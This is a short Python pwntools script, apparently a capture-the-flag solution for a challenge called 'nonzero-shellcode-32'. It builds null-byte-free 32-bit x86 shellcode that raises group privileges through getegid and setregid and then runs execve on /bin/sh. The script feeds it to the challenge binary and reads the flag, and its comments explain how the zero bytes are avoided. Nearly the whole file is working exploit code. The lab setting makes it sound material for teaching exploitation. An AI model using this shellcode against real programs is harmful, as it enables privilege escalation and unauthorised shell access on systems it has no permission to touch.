from pwn import *
import re

context.arch = 'i386'

# To avoid null bytes, I used push/pop $50 instead of a direct mov to RAX,
#   then triggered the interrupt for getegid() and captured the result.

# For setregid(), I moved the ID into EBX and ECX. To keep the shellcode
#   non-zero, I again used the push/pop trick for syscall 71 instead of
#   a mov instruction, then executed the interrupt.

# To handle the "//bin/sh" string without zeros, I first cleared EDX
#   using xor %edx, %edx and pushed it to the stack as a null terminator.
#   I then pushed the string in reverse, and moved the stack pointer
#   into EBX to serve as the path argument.

# Finally, I used xor to clear ECX, and the push/pop trick for syscall 11
#   to execute execve(). This ensures the final machine code contains
#   absolutely no '00' bytes.

shellcode = '''
    .att_syntax
    .att_mnemonic
    
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f6e
    push $0x69622f2f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
'''

shellcode_bytes = asm(shellcode)

with open('shellcode.bin', 'wb') as f:
    f.write(shellcode_bytes)

io = process('./nonzero-shellcode-32')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
